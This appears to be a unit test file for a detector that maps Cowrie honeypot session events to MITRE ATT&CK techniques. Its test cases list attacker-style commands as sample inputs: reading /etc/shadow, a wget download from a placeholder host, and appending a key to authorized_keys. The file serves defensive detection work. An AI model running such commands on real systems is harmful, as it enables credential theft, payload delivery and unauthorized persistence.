import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "web"))
from mitre import map_session


def command(text):
    return {"eventid": "cowrie.command.input", "input": text}


def ids(*events):
    return [t["id"] for t in map_session(list(events))]


class MitreTest(unittest.TestCase):
    def test_command_rules(self):
        cases = [  # technique, matching command, non-matching command
            ("T1033", "whoami", "echo whoami"),
            ("T1082", "uname -a", "echo uname"),
            ("T1087.001", "cat /etc/passwd", "cat /etc/hosts"),
            ("T1003.008", "cat /etc/shadow", "cat /etc/passwd"),
            ("T1105", "cd /tmp; wget http://x.invalid/a", "man wget"),
            ("T1222.002", "chmod +x a.sh", "chmod 600 a.sh"),
            ("T1053.003", "crontab -e", "crontab -l"),
            ("T1098.004", "echo key >> ~/.ssh/authorized_keys", "cat ~/.ssh/authorized_keys"),
        ]
        for technique, yes, no in cases:
            self.assertIn(technique, ids(command(yes)), yes)
            self.assertNotIn(technique, ids(command(no)), no)

    def test_login_rules(self):
        fail = {"eventid": "cowrie.login.failed"}
        self.assertEqual(ids(fail, fail), [])
        self.assertEqual(ids(fail, fail, fail), ["T1110.001"])
        self.assertEqual(ids({"eventid": "cowrie.login.success"}), ["T1078"])

    def test_evidence_points_to_events(self):
        download = {"eventid": "cowrie.session.file_download", "url": "http://x.invalid/a"}
        result = map_session([command("wget http://x.invalid/a"), download])
        self.assertEqual(result[0]["events"], [0, 1])


if __name__ == "__main__":
    unittest.main()
